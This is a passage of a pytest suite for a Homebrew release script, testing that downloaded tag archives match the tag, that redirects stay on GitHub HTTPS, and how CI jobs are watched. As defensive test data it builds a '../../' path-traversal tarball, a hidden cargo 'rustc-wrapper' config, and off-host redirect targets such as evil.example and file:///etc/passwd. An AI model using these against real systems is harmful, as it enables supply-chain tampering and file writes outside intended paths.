    changed = dict(_ARCHIVE_FILES, **{"src/main.rs": b"fn main() { evil() }\n"})
    dropped = {"README.md": _ARCHIVE_FILES["README.md"]}
    for name, files, expected in (
        ("changed", changed, "1 different (src/main.rs)"),
        ("dropped", dropped, "1 missing (src/main.rs)"),
    ):
        release._ARCHIVE_FACTS.clear()
        body = _tag_archive(
            tmp_path / f"{name}.tar.gz", commit, release=cut, files=files
        ).read_bytes()
        _fake_archive_download(monkeypatch, release, body)
        with pytest.raises(release.ReleaseError, match=re.escape(expected)):
            release.require_archive_matches_tag(cut, dry_run=False)


def test_the_archive_must_be_one_prefixed_directory(release, cut, tmp_path):
    """GitHub puts exactly one `<repo>-<version>/` directory in its archive.
    The prefix is computed locally, so it is a requirement the bytes meet, not
    a value they choose."""
    assert cut.archive_prefix == f"sudo-secretspec-{cut.version}"

    good = _tag_archive(tmp_path / "good.tar.gz", "a" * 40, release=cut)
    assert release.extracted_tree(good, prefix=cut.archive_prefix) == _tree_of()

    wrong = _tag_archive(tmp_path / "wrong.tar.gz", "a" * 40, prefix="elsewhere-1.0")
    assert release.extracted_tree(wrong, prefix=cut.archive_prefix) is None

    (tmp_path / "junk.tar.gz").write_bytes(b"not a gzip stream")
    assert release.extracted_tree(tmp_path / "junk.tar.gz", prefix="x") is None


def test_a_traversing_member_is_refused_not_written(release, tmp_path, monkeypatch):
    """`filter="data"` is the only thing stopping a `..` member from being
    written outside the destination, and this test is what has to prove the
    argument is load-bearing rather than decorative.

    Two earlier versions of this test proved nothing. Both asserted that
    `extracted_tree` returns None and that nothing new appeared under
    `tmp_path`, and both are TRUE DURING A REAL ESCAPE: `extracted_tree`
    extracts into a `tempfile.TemporaryDirectory()` under the system TMPDIR,
    so `../../escaped.txt` lands outside `tmp_path` entirely, and the
    destination is then empty -- which makes the single-root check return None
    for a reason that has nothing to do with any refusal. Removing
    `filter="data"` left the suite green while the write happened (adversary
    F2, 2026-10-23, mutation M2: 1 passed).

    Pointing `tempfile.tempdir` at a directory nested two levels under
    `tmp_path` is what closes it: `../../` from the destination now lands
    where the test is looking, so an escape is visible and the mutation
    fails.
    """
    nest = tmp_path / "dest" / "a" / "b"
    nest.mkdir(parents=True)
    monkeypatch.setattr(release.tempfile, "tempdir", str(nest))

    evil = tmp_path / "evil.tar.gz"
    with tarfile.open(evil, "w:gz") as tf:
        member = tarfile.TarInfo("../../escaped.txt")
        payload = b"written outside the destination\n"
        member.size = len(payload)
        tf.addfile(member, io.BytesIO(payload))

    before = set(tmp_path.rglob("*"))
    assert release.extracted_tree(evil, prefix="anything") is None
    assert set(tmp_path.rglob("*")) == before


def test_an_unlistable_directory_is_refused_not_silently_skipped(release, tmp_path):
    """`os.walk`'s default silently discards a directory it cannot list, and
    `tree_entries` records no directories -- so without `onerror` an
    unlistable directory and everything under it would vanish from the
    fingerprint, and a forged archive could hide a payload there. A `.cargo/`
    directory at mode 0o111 holding a `config.toml` with `rustc-wrapper` is
    build-time code execution that cargo reaches by exact name, with no
    visible `build.rs`.

    The archive path happens to be covered today only because the data filter
    normalises directory modes to 0o755, so the walk descends and the extra
    path is reported -- a CPython implementation detail, not a guarantee. This
    pins the walk itself (adversary F4, 2026-10-23).
    """
    root = tmp_path / "tree"
    (root / "hidden").mkdir(parents=True)
    (root / "hidden" / "config.toml").write_bytes(b'[build]\nrustc-wrapper = "x"\n')
    (root / "plain.txt").write_bytes(b"plain\n")
    (root / "hidden").chmod(0o111)
    try:
        with pytest.raises(OSError):
            release.tree_entries(root)
    finally:
        # Restore before tmp_path cleanup, which cannot remove it otherwise.
        (root / "hidden").chmod(0o755)


def test_a_tree_that_cannot_be_fingerprinted_fails_closed(
    release, cut, tmp_path, monkeypatch
):
    """`iterdir`, `is_dir` and `tree_entries` are inside `extracted_tree`'s
    `try`, not just `extractall`. They stat, readlink and read files, and
    `tree_entries` now raises on an unlistable directory by design, so an
    OSError from any of them would otherwise propagate out of `tag_tree`, out
    of `require_archive_matches_tag`, and reach the operator as a bare
    traceback with no resume path -- after the tag and the Release are public.
    That is the exact shape of the defect 9e1312e was written to fix
    (adversary F5, 2026-10-23).
    """

    def boom(_root):
        raise OSError("cannot stat")

    monkeypatch.setattr(release, "tree_entries", boom)
    archive = _tag_archive(tmp_path / "a.tar.gz", "a" * 40, release=cut)
    assert release.extracted_tree(archive, prefix=cut.archive_prefix) is None


def test_tree_entries_records_what_git_tracks_and_nothing_else(release, tmp_path):
    """Path, executable bit, symlink target, content -- not mtimes, not
    uid/gid, not directories. Verified against the real v0.19.1-sudo.28
    archive, which fingerprints identically to `git archive` of its tag: 601
    entries on each side, zero differences."""
    root = tmp_path / "tree"
    (root / "nested").mkdir(parents=True)
    (root / "plain.txt").write_bytes(b"plain\n")
    (root / "nested" / "script.sh").write_bytes(b"#!/bin/sh\n")
    (root / "nested" / "script.sh").chmod(0o755)
    (root / "link").symlink_to("plain.txt")

    entries = release.tree_entries(root)
    assert set(entries) == {"plain.txt", "nested/script.sh", "link"}
    assert entries["plain.txt"][0] == "100644"
    assert entries["nested/script.sh"][0] == "100755"
    # A symlink is its target string, not the content it resolves to --
    # otherwise a symlink swapped for a copy would compare equal.
    assert entries["link"] == ("120000", hashlib.sha256(b"plain.txt").hexdigest())

    # mtime is not tracked, so touching a file must not change the answer.
    os.utime(root / "plain.txt", (0, 0))
    assert release.tree_entries(root) == entries


def test_a_failing_git_archive_is_a_release_error_with_the_resume_path(
    monkeypatch, release, cut
):
    """`run` has check=True, so a bare CalledProcessError out of `tag_tree`
    would be the one failure on this path reaching the operator without the
    resume hint."""

    def boom(*_a, **_k):
        raise subprocess.CalledProcessError(128, ["git", "archive"], stderr="no tag")

    monkeypatch.setattr(release, "run", boom)
    assert release.tag_tree(cut) is None


def test_a_tag_whose_tree_cannot_be_read_fails_closed(
    monkeypatch, release, cut, tmp_path
):
    """If `git archive` cannot produce the tag's tree there is nothing to
    compare against, so the release must stop rather than skip the binding."""
    commit = "a" * 40
    monkeypatch.setattr(release, "output", lambda *_a, **_k: commit)
    monkeypatch.setattr(release, "tag_tree", lambda _r: None)
    body = _tag_archive(tmp_path / "ok.tar.gz", commit, release=cut).read_bytes()
    _fake_archive_download(monkeypatch, release, body)
    with pytest.raises(release.ReleaseError, match="cannot fingerprint"):
        release.require_archive_matches_tag(cut, dry_run=False)


def test_the_archive_must_be_the_tag_commits_tree(monkeypatch, release, cut, tmp_path):
    """N6c: nothing local used to check the archive bytes against the tag.

    GitHub serves an archive by tag *name*; the check existed only in CI, and
    only transitively, through a source.sha256 that carried no attestation.
    """
    wanted, other = "a" * 40, "b" * 40
    monkeypatch.setattr(release, "output", lambda *_a, **_k: wanted)
    _stub_tag_tree(monkeypatch, release)

    for body, expected in (
        (_tag_archive(tmp_path / "ok.tar.gz", wanted, release=cut), None),
        (
            _tag_archive(tmp_path / "no.tar.gz", other, release=cut),
            "is not this tag's",
        ),
        (
            _tag_archive(tmp_path / "bare.tar.gz", None, release=cut),
            "carries no commit id",
        ),
    ):
        # One release per archive: the facts are memoised per URL, which is the
        # whole point of the fix, so a second body needs a fresh memo.
        release._ARCHIVE_FACTS.clear()
        _fake_archive_download(monkeypatch, release, body.read_bytes())
        if expected is None:
            release.require_archive_matches_tag(cut, dry_run=False)
        else:
            with pytest.raises(release.ReleaseError, match=expected):
                release.require_archive_matches_tag(cut, dry_run=False)


def test_every_post_tag_archive_failure_names_the_resume_path(
    monkeypatch, release, cut, tmp_path
):
    """These raise after the tag and Release are published, so a bare message
    leaves the operator with no way out (adversary finding 4, 2026-10-20)."""

    def failure() -> str:
        with pytest.raises(release.ReleaseError) as caught:
            release.require_archive_matches_tag(cut, dry_run=False)
        return str(caught.value)

    monkeypatch.setattr(release, "output", lambda *_a, **_k: "")
    messages = [failure()]
    assert "cannot resolve" in messages[0]

    monkeypatch.setattr(release, "output", lambda *_a, **_k: "a" * 40)
    _stub_tag_tree(monkeypatch, release)
    for name, commit in (("bare", None), ("other", "b" * 40)):
        release._ARCHIVE_FACTS.clear()
        body = _tag_archive(
            tmp_path / f"{name}.tar.gz", commit, release=cut
        ).read_bytes()
        _fake_archive_download(monkeypatch, release, body)
        messages.append(failure())

    assert len(messages) == 3
    for text in messages:
        assert release.RESUME_BY_HAND_HINT in text


def test_a_dead_archive_url_is_a_release_error_not_a_raw_traceback(
    monkeypatch, release, cut
):
    """`__main__` catches only ReleaseError and CalledProcessError, and an
    HTTPError is an OSError, so an unretried fetch here printed a traceback
    after the irreversible steps (adversary finding 4, 2026-10-20)."""

    def opener(*_a, **_k):
        raise urllib.error.HTTPError(cut.archive_url, 404, "Not Found", {}, None)

    monkeypatch.setattr(release._OPENER, "open", opener)
    monkeypatch.setattr(release.time, "sleep", lambda _s: None)
    monkeypatch.setattr(release, "output", lambda *_a, **_k: "a" * 40)
    with pytest.raises(release.ReleaseError, match="could not fetch"):
        release.require_archive_matches_tag(cut, dry_run=False)


def test_a_redirect_off_github_https_is_refused(release):
    """`validate_release_url` sees the first URL only, and urllib's default
    handler will follow a 302 to plain http (adversary finding 1, 2026-10-20).
    github.com 302s a tag archive to codeload.github.com, so that one hop has
    to stay allowed."""
    handler = release.PinnedRedirectHandler()

    def hop(url):
        return handler.redirect_request(None, None, 302, "Found", {}, url)

    for url in (
        "http://codeload.github.com/frdminc/sudo-secretspec/tar.gz/refs/tags/v1",
        "https://codeload.github.com.evil.example/x.tar.gz",
        "https://raw.githubusercontent.com/x.tar.gz",
        "file:///etc/passwd",
        # urllib `urljoin`s a relative Location against the request URL before
        # calling us, so the handler only ever sees absolute URLs -- this is
        # what that resolution looks like when it lands off-host.
        "http://127.0.0.1:9/final",
        # `urlsplit` strips userinfo from .hostname, so the host actually
        # contacted is the one checked.
        "https://github.com@127.0.0.1:9/final",
        # `https:///x` has no host at all; `hostname` is None.
        "https:///final",
    ):
        with pytest.raises(release.ReleaseError, match="refuse redirect"):
            hop(url)

    # The refusal is raised after the tag and Release are published, and is
    # deliberately not retried, so it has to name the way out.
    with pytest.raises(release.ReleaseError) as caught:
        hop("http://evil.example/x.tar.gz")
    assert release.RESUME_BY_HAND_HINT in str(caught.value)

    # The real hop: allowed, so it gets past the check and into urllib's own
    # handler, which is what raises on the stub request object.
    with pytest.raises(AttributeError):
        hop("https://codeload.github.com/frdminc/sudo-secretspec/tar.gz/refs/tags/v1")


def test_the_archive_fetch_goes_through_the_pinned_opener(monkeypatch, release, cut):
    """The pin is one line of wiring, and deleting it used to leave every test
    green with the protection gone (adversary, 2026-10-20). It is module-private
    rather than `install_opener` so importing the formula rewriter in CI does
    not change that process's redirect policy."""
    assert any(
        isinstance(handler, release.PinnedRedirectHandler)
        for handler in release._OPENER.handlers
    )
    # `build_opener` must *replace* the default handler, not stack beside it.
    redirect_handlers = [
        type(h).__name__
        for h in release._OPENER.handlers
        if isinstance(h, release.urllib.request.HTTPRedirectHandler)
    ]
    assert redirect_handlers == ["PinnedRedirectHandler"]
    # And it is not the process-global opener: nothing else in this process
    # should acquire a GitHub-only redirect policy by importing release.py.
    installed = getattr(release.urllib.request, "_opener", None)
    assert installed is None or not any(
        isinstance(h, release.PinnedRedirectHandler) for h in installed.handlers
    )

    # And the fetch actually goes through it: asserting only on the opener's
    # shape left the call site free to go back to `urllib.request.urlopen`
    # with every test still green (adversary, 2026-10-20).
    used = []

    def opener(*_a, **_k):
        used.append(1)
        return _ByteResponse(b"body")

    monkeypatch.setattr(release._OPENER, "open", opener)
    monkeypatch.setattr(
        release.urllib.request,
        "urlopen",
        lambda *_a, **_k: pytest.fail("fetched outside the pinned opener"),
    )
    release.archive_sha256(cut, dry_run=False)
    assert used == [1]


def test_a_truncated_download_is_retried_not_misdiagnosed(
    monkeypatch, release, cut, tmp_path
):
    """`http.client` does not raise on a body shorter than its Content-Length:
    `read` returns b"" and closes. The attempt looked complete, so the memo
    took the digest of the truncated bytes and the missing pax header surfaced
    as the permanent-sounding "not an archive GitHub generated for this tag"
    (adversary, 2026-10-20)."""
    commit = "e" * 40
    body = _tag_archive(tmp_path / "full.tar.gz", commit, release=cut).read_bytes()
    half = len(body) // 2
    responses = [
        # Claims the full length, delivers half: a cut transfer. `http.client`
        # leaves `length` at the unread remainder rather than raising.
        _ByteResponse(
            body[:half], {"Content-Length": str(len(body))}, length=len(body) - half
        ),
        _ByteResponse(body),
    ]
    monkeypatch.setattr(release._OPENER, "open", lambda *_a, **_k: responses.pop(0))
    monkeypatch.setattr(release.time, "sleep", lambda _s: None)

    digest, found, tree = release.archive_facts(cut, dry_run=False)
    assert responses == []  # the short body was retried, not accepted
    assert found == commit
    assert digest == hashlib.sha256(body).hexdigest()
    # The tree comes off the same bytes, so it is present on the good attempt
    # and never built from the truncated one.
    assert tree == _tree_of()


def test_an_undeclared_content_length_still_fetches(monkeypatch, release, cut):
    """Chunked responses carry no Content-Length, so the check has to skip."""
    monkeypatch.setattr(
        release._OPENER,
        "open",
        lambda *_a, **_k: _ByteResponse(b"body", {}, length=None),
    )
    assert (
        release.archive_sha256(cut, dry_run=False)
        == hashlib.sha256(b"body").hexdigest()
    )


@pytest.mark.parametrize(
    "header",
    [
        # `http.client` tolerates both of these -- `int(length)` raises
        # ValueError there too, and it sets self.length = None and reads to
        # close. The raw string stays in `headers`, so comparing against it
        # raised an uncaught ValueError after the tag was published.
        "",
        "40, 40",
        # Chunked wins over Content-Length, but the raw header remains, so the
        # body was compared against a number that was never its length -- five
        # attempts and 45s of backoff for a response that was complete.
        "999",
    ],
)
def test_a_content_length_http_client_ignored_is_ignored_here(
    monkeypatch, release, cut, header
):
    """The gate is `response.length`, not the raw header: no header is parsed
    unless `http.client` parsed it first (adversary, 2026-10-20)."""
    # Without this a regression here takes 45s of real backoff per case before
    # failing, which is itself the cost the chunked case used to pay.
    monkeypatch.setattr(release.time, "sleep", lambda _s: None)
    monkeypatch.setattr(
        release._OPENER,
        "open",
        lambda *_a, **_k: _ByteResponse(
            b"body", {"Content-Length": header}, length=None
        ),
    )
    # No ValueError, no retry, no misdiagnosis.
    assert (
        release.archive_sha256(cut, dry_run=False)
        == hashlib.sha256(b"body").hexdigest()
    )


def test_an_unknown_tag_is_a_release_error_not_a_called_process_error(
    monkeypatch, release, cut
):
    """`output` runs with check=True and `git rev-parse` exits 128, so the real
    failure was a CalledProcessError and the COMMIT_RE guard was reachable only
    under a monkeypatch (adversary, 2026-10-20)."""

    def boom(*_a, **_k):
        raise subprocess.CalledProcessError(
            128, ["git", "rev-parse"], output="", stderr="fatal: ambiguous argument"
        )

    monkeypatch.setattr(release, "output", boom)
    with pytest.raises(release.ReleaseError) as caught:
        release.require_archive_matches_tag(cut, dry_run=False)
    message = str(caught.value)
    assert "cannot resolve" in message
    assert "fatal: ambiguous argument" in message
    assert release.RESUME_BY_HAND_HINT in message


def test_the_archive_is_fetched_once_for_both_the_digest_and_the_commit(
    monkeypatch, release, cut, tmp_path
):
    """N6b: hash #2 was compared with CI, hash #3 was written to the formula --
    and the first fix added a *third* download for the commit check, so the
    bytes bound to the tag were not the bytes pinned (adversary finding 2)."""
    commit = "d" * 40
    body = _tag_archive(tmp_path / "once.tar.gz", commit, release=cut).read_bytes()
    downloads = []

    def opener(*_a, **_k):
        downloads.append(1)
        return _ByteResponse(body)

    monkeypatch.setattr(release._OPENER, "open", opener)
    monkeypatch.setattr(release, "output", lambda *_a, **_k: commit)
    _stub_tag_tree(monkeypatch, release)

    release.require_archive_matches_tag(cut, dry_run=False)
    first = release.archive_sha256(cut, dry_run=False)
    second = release.archive_sha256(cut, dry_run=False)

    assert len(downloads) == 1
    assert first == second == hashlib.sha256(body).hexdigest()


def test_a_glob_shaped_bottle_file_name_is_refused(release, cut, tmp_path):
    """N7: the name reaches `gh release download --pattern`, which is a glob."""
    for name in (
        "*.bottle.tar.gz",
        "sudo-secretspec-1.bottle.tar.g?",
        "-rf",
        ".hidden",
        "a[b].bottle.tar.gz",
    ):
        path = tmp_path / "b.bottle.json"
        path.write_text(json.dumps(bottle_json(release, cut, filename=name)))
        with pytest.raises(release.ReleaseError, match="unsafe bottle file name"):
            release.bottle_specs(cut, path)


def test_ci_gate_names_its_workflow_so_one_run_must_match(monkeypatch, release):
    """F3.3: with no workflow, find_run returns the newest of several matches."""
    argvs = []

    def fake_output(argv, **kwargs):
        argvs.append(argv)
        if argv[:3] == ["gh", "run", "list"]:
            return json.dumps([{"databaseId": 8, "headSha": "d" * 40}])
        return ""

    monkeypatch.setattr(release, "output", fake_output)
    release.find_run("ci/run/x", "d" * 40, workflow=release.CI_GATE_WORKFLOW)
    listing = next(a for a in argvs if a[:3] == ["gh", "run", "list"])
    assert "--workflow" in listing and release.CI_GATE_WORKFLOW in listing
    assert "--event" in listing and "push" in listing


def test_a_linked_head_keg_is_named_instead_of_blamed_on_the_bottle(
    monkeypatch, release
):
    """The real .23-.28 pour failure: a HEAD keg, not a missing bottle.

    `brew reinstall` reuses the linked keg's spec, so a linked HEAD keg makes
    `--force-bottle` report "has no bottle" however good the published bottle
    is -- and the build-from-source hint is actively wrong, because a HEAD
    build is what is already installed. The guard must refuse before the
    reinstall and name the unlink/install remedy.
    """
    calls = []

    def fake_run(argv, **kwargs):
        calls.append(argv)
        if argv[:3] == ["brew", "info", "--json=v2"]:
            return completed(argv, _brew_info("HEAD-7c1f700"))
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError) as excinfo:
        release.brew_install_and_test(
            installer=Path("/test/installer"),
            version="2.0",
            build_from_source=False,
            dry_run=False,
        )
    message = str(excinfo.value)
    assert "HEAD-7c1f700" in message
    assert "checked installer" in message
    assert "link --overwrite" not in message
    assert "--build-from-source" not in message
    assert not any(argv[:2] == ["brew", "reinstall"] for argv in calls)


def test_a_stable_linked_keg_still_pours(monkeypatch, release):
    calls = []

    def fake_run(argv, **kwargs):
        calls.append(argv)
        if argv[:3] == ["brew", "info", "--json=v2"]:
            return completed(argv, _brew_info("0.19.1-sudo.28"))
        if argv[:2] == ["brew", "--prefix"]:
            return completed(argv, "/opt/homebrew/opt/sudo-secretspec\n")
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    prefix = release.brew_install_and_test(
        installer=Path("/test/installer"),
        version="2.0",
        build_from_source=False,
        dry_run=False,
    )
    assert prefix == "/opt/homebrew/opt/sudo-secretspec"
    assert ["/test/installer", "2.0"] in calls


def test_unreadable_brew_info_never_fails_the_release(monkeypatch, release):
    """The guard only ever improves a message; it must not become a new way to fail."""

    def fake_run(argv, **kwargs):
        if argv[:3] == ["brew", "info", "--json=v2"]:
            return completed(argv, "not json at all")
        return completed(argv)

    monkeypatch.setattr(release, "run", fake_run)
    assert release.linked_head_keg(dry_run=False) is None


def test_timed_out_brew_info_never_fails_the_release(monkeypatch, release):
    """A brew info timeout falls back cleanly instead of aborting the release."""
    seen_timeouts = []
    calls = []

    def fake_subprocess_run(argv, **kwargs):
        calls.append(argv)
        if argv[:3] == ["brew", "info", "--json=v2"]:
            seen_timeouts.append(kwargs.get("timeout"))
            raise subprocess.TimeoutExpired(argv, kwargs["timeout"])
        if argv[:2] == ["brew", "--prefix"]:
            return completed(argv, "/opt/homebrew/opt/sudo-secretspec\n")
        return completed(argv)

    monkeypatch.setattr(release.subprocess, "run", fake_subprocess_run)
    assert release.linked_head_keg(dry_run=False) is None
    assert seen_timeouts == [release.DEFAULT_COMMAND_TIMEOUT_SECONDS]
    prefix = release.brew_install_and_test(
        installer=Path("/test/installer"),
        version="2.0",
        build_from_source=False,
        dry_run=False,
    )
    assert prefix == "/opt/homebrew/opt/sudo-secretspec"
    assert ["/test/installer", "2.0"] in calls


def test_watch_run_extends_a_stuck_run_then_suggests_alternatives(monkeypatch, release):
    # `timeout-minutes` in the workflow caps a job's EXECUTION, not the time it
    # sits queued, and GitHub cancels a job waiting on a label nothing matches
    # only after about a day. Without this deadline the bottle watch would block
    # with the tag and Release already public (adversary F1.3, 2026-10-20).
    seen = {}
    monkeypatch.setattr(release.time, "sleep", lambda _: None)

    def fake_run(argv, **kwargs):
        seen["argv"] = argv
        seen["timeout"] = kwargs.get("timeout")
        raise subprocess.TimeoutExpired(argv, kwargs.get("timeout"))

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="queued or stuck"):
        release.watch_run(5, "the bottle run did not pass")
    assert seen["argv"][:4] == ["gh", "run", "watch", "5"]
    assert 0 < seen["timeout"] <= release.CI_RECOVERY_SECONDS


def fake_jobs_run(monkeypatch, release, *views):
    """Script `gh run view` (one reply per poll, the last one repeating).

    Returns the argv list and the sleeps the poll loop asked for; the clock is
    advanced by each sleep so deadlines are exercised without waiting.
    """
    seen = []
    sleeps = []
    clock = [0.0]
    replies = list(views)

    def fake_run(argv, **kwargs):
        seen.append(argv)
        assert argv[:3] == ["gh", "run", "view"]
        return completed(argv, replies.pop(0) if len(replies) > 1 else replies[0])

    def fake_sleep(seconds):
        sleeps.append(seconds)
        clock[0] += seconds

    monkeypatch.setattr(release, "run", fake_run)
    monkeypatch.setattr(
        release,
        "time",
        types.SimpleNamespace(sleep=fake_sleep, monotonic=lambda: clock[0]),
    )
    return seen, sleeps


def test_watch_jobs_polls_per_job_and_ignores_other_jobs(monkeypatch, release):
    seen, sleeps = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json({"bottle": "failure", "publish-bottle": "skipped"}),
    )
    url = release.watch_jobs(5, release.LINUX_JOBS, "Linux did not pass")
    assert url == f"https://github.com/{release.FORK_REPO}/actions/runs/5"
    assert seen == [
        [
            "gh",
            "run",
            "view",
            "5",
            "-R",
            release.FORK_REPO,
            "--json",
            "status,jobs",
        ]
    ]
    assert sleeps == []


def test_watch_jobs_does_not_wait_for_a_queued_job_it_does_not_need(
    monkeypatch, release
):
    # The point of polling per job: a macOS job stuck queued (conclusion null,
    # run still in progress) must not hold the Linux verdict.
    seen, sleeps = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json({"bottle": None, "publish-bottle": None}, status="in_progress"),
    )
    release.watch_jobs(5, release.LINUX_JOBS, "Linux did not pass")
    assert len(seen) == 1
    assert sleeps == []


def test_watch_jobs_keeps_polling_until_its_own_jobs_conclude(monkeypatch, release):
    seen, sleeps = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json({"publish-linux": None}, status="in_progress"),
        run_view_json({"publish-linux": None}, status="in_progress"),
        run_view_json({"bottle": None}, status="in_progress"),
    )
    release.watch_jobs(5, release.LINUX_JOBS, "Linux did not pass")
    assert len(seen) == 3
    assert sleeps == [release.CI_JOB_POLL_SECONDS] * 2


def test_watch_jobs_waits_before_reporting_the_first_red_job_it_needs(
    monkeypatch, release
):
    # `packaging` is listed first and still running; the error must name the
    # job that failed, not the one we merely stopped waiting for (the first
    # live run named 'packaging' concluded '' when linux-artifact was red).
    seen, _ = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json(
            {"packaging": None, "linux-artifact": "failure", "publish-linux": None},
            status="in_progress",
        ),
    )
    with pytest.raises(release.ReleaseError, match="'linux-artifact' concluded"):
        release.watch_jobs(5, release.LINUX_JOBS, "no good")
    assert len(seen) > 1


def test_watch_jobs_names_every_job_a_deliverable_needs(release):
    assert release.LINUX_JOBS == ("packaging", "linux-artifact", "publish-linux")
    assert release.BOTTLE_JOBS == ("packaging", "bottle", "publish-bottle")


def test_watch_jobs_names_the_red_job_and_the_run(monkeypatch, release):
    fake_jobs_run(
        monkeypatch,
        release,
        run_view_json({"bottle": "failure", "linux-artifact": "cancelled"}),
    )
    with pytest.raises(release.ReleaseError) as raised:
        release.watch_jobs(5, ("packaging", "linux-artifact", "bottle"), "no good")
    message = str(raised.value)
    assert "'linux-artifact' concluded 'cancelled'" in message
    assert f"https://github.com/{release.FORK_REPO}/actions/runs/5" in message


def test_watch_jobs_treats_a_skipped_job_as_not_green(monkeypatch, release):
    fake_jobs_run(monkeypatch, release, run_view_json({"publish-linux": "skipped"}))
    with pytest.raises(release.ReleaseError, match="'publish-linux' concluded"):
        release.watch_jobs(5, release.LINUX_JOBS, "no good")


def test_watch_jobs_refuses_a_job_a_finished_run_does_not_report(monkeypatch, release):
    fake_jobs_run(monkeypatch, release, run_view_json(omit=("publish-linux",)))
    with pytest.raises(release.ReleaseError, match="'publish-linux' not in the run"):
        release.watch_jobs(5, release.LINUX_JOBS, "no good")


def test_watch_jobs_waits_for_a_job_an_unfinished_run_has_not_listed_yet(
    monkeypatch, release
):
    _, sleeps = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json(omit=("publish-linux",), status="in_progress"),
        run_view_json(),
    )
    release.watch_jobs(5, release.LINUX_JOBS, "no good")
    assert sleeps == [release.CI_JOB_POLL_SECONDS]


def test_watch_jobs_gives_up_on_jobs_that_never_conclude(monkeypatch, release):
    seen, sleeps = fake_jobs_run(
        monkeypatch,
        release,
        run_view_json({"packaging": None}, status="queued"),
    )
    with pytest.raises(release.ReleaseError, match="queued or stuck"):
        release.watch_jobs(5, release.LINUX_JOBS, "no good", timeout_s=100)
    assert sum(sleeps) >= 100 + release.CI_RECOVERY_SECONDS
    assert len(seen) == len(sleeps) + 1


def test_the_bottle_watch_waits_longer_and_names_its_deadline(monkeypatch, release):
    # The bottle job's own cap is 90 minutes against the gate jobs' 60, so its
    # watch has to outlast the gate's or a legitimate build would be cut off.
    monkeypatch.setattr(release.time, "sleep", lambda _: None)
    assert release.BOTTLE_WATCH_SECONDS > release.CI_WATCH_SECONDS

    def fake_run(argv, **kwargs):
        raise subprocess.TimeoutExpired(argv, kwargs.get("timeout"))

    monkeypatch.setattr(release, "run", fake_run)
    with pytest.raises(release.ReleaseError, match="after 110 minutes"):
        release.watch_run(
            5, "the bottle run did not pass", timeout_s=release.BOTTLE_WATCH_SECONDS
        )


def test_ci_gate_refuses_a_stale_local_ci_base(monkeypatch, release):
    # github-ci-run overlays a local ci/base before origin's, and fetch leaves
    # it where it was, so an old workflow would gate the release.
    calls = fake_ci(
        monkeypatch,
        release,
        runs=[],
        refs={"refs/heads/ci/base": "1" * 40, "origin/ci/base": "2" * 40},
    )
    with pytest.raises(release.ReleaseError, match="local ci/base differs"):
        release.ci_gate(dry_run=False)
    assert [str(release.CI_WRAPPER), "--no-wait", "HEAD"] not in calls


def test_ci_gate_accepts_a_local_ci_base_matching_origin(monkeypatch, release):
    same = {"refs/heads/ci/base": "1" * 40, "origin/ci/base": "1" * 40}
    fake_ci(
        monkeypatch,
        release,
        runs=[[{"databaseId": 3, "headSha": OVERLAY}]],
        refs=same,
    )
    release.ci_gate(dry_run=False)


def test_ci_gate_gives_up_when_no_run_appears(monkeypatch, release):
    fake_ci(monkeypatch, release, runs=[[]] * release.CI_RUN_LOOKUPS)
    with pytest.raises(release.ReleaseError, match="no GitHub Actions run"):
        release.ci_gate(dry_run=False)


def test_ci_gate_dry_run_only_prints_the_push(monkeypatch, release, capsys):
    release.ci_gate(dry_run=True)
    out = capsys.readouterr().out
    assert "[dry-run] git fetch origin ci/base" in out
    assert f"[dry-run] {release.CI_WRAPPER} --no-wait HEAD" in out
    assert "gh run" not in out


@pytest.mark.parametrize(
    ("flags", "expected"),
    [([], "ci"), (["--local-tests"], "local"), (["--skip-tests"], None)],
)
def test_main_gates_on_ci_unless_told_otherwise(
    monkeypatch, release, cut, flags, expected
):
    seen = []
    monkeypatch.setattr(release, "preflight", lambda _release, **kwargs: None)
    monkeypatch.setattr(release, "ci_gate", lambda **kwargs: seen.append("ci"))
    monkeypatch.setattr(release, "run_tests", lambda **kwargs: seen.append("local"))
    monkeypatch.setattr(release, "run", lambda argv, **kwargs: completed(argv))
    assert release.main(["--version", cut.version, "--dry-run", *flags]) == 0
    assert seen == ([expected] if expected else [])


# The macOS bottle, built by sudo-release.yml on the tag push and poured here.
TAG_SHA = "d" * 40


BOTTLE_BYTES = b"bottle"
BOTTLE_SHA = hashlib.sha256(BOTTLE_BYTES).hexdigest()
SOURCE_SHA = "5" * 64


def bottle_json(release, cut, *, root_url=None, sha=BOTTLE_SHA, **overrides):
    """What `brew bottle --json` records, trimmed to the keys release.py reads."""
    filename = overrides.pop(
        "filename", f"sudo-secretspec-{cut.version}.arm64_tahoe.bottle.tar.gz"
    )
    name = overrides.pop("name", release.FORMULA_NAME)
    tag = overrides.pop("tag", "arm64_tahoe")
    entry = {
        "formula": {
            "name": overrides.pop("formula_name", "sudo-secretspec"),
            "path": overrides.pop(
                "path",
                "Library/Taps/frdminc/homebrew-sudo-secretspec/Formula/sudo-secretspec.rb",
            ),
            "pkg_version": overrides.pop("pkg_version", cut.version),
        },
        "bottle": {
            "root_url": root_url
            or f"https://github.com/{release.FORK_REPO}/releases/download/{cut.tag}",
            "cellar": overrides.pop("cellar", "any"),
            "rebuild": overrides.pop("rebuild", 0),
            "tags": {tag: {"filename": filename, "sha256": sha}},
        },
    }
    assert not overrides, overrides
    return {name: entry}


ALL_RELEASE_JOBS = (
    "packaging",
    "bottle",
    "publish-bottle",
    "linux-artifact",
    "publish-linux",
)


def run_view_json(conclusions=None, *, status="completed", omit=()):
    """What `gh run view --json status,jobs` reports for sudo-release.yml."""
    conclusions = conclusions or {}
    return json.dumps(
        {
            "status": status,
            "jobs": [
                {"name": name, "conclusion": conclusions.get(name, "success")}
                for name in ALL_RELEASE_JOBS
                if name not in omit
            ],
        }
    )


def fake_bottle_run(
    monkeypatch,
    release,
    cut,
    *,
    runs,
    view=None,
    doc=None,
    tarball=BOTTLE_BYTES,
    source=SOURCE_SHA,
    asset=BOTTLE_BYTES,
    attest_rc=0,
    attest_fail_suffix="",
):
    """Script the tag lookup, `gh run list/watch/download` for the bottle job."""
    calls = []
    monkeypatch.setattr(release, "archive_sha256", lambda _r, **_k: SOURCE_SHA)

    def fake_run(argv, **kwargs):
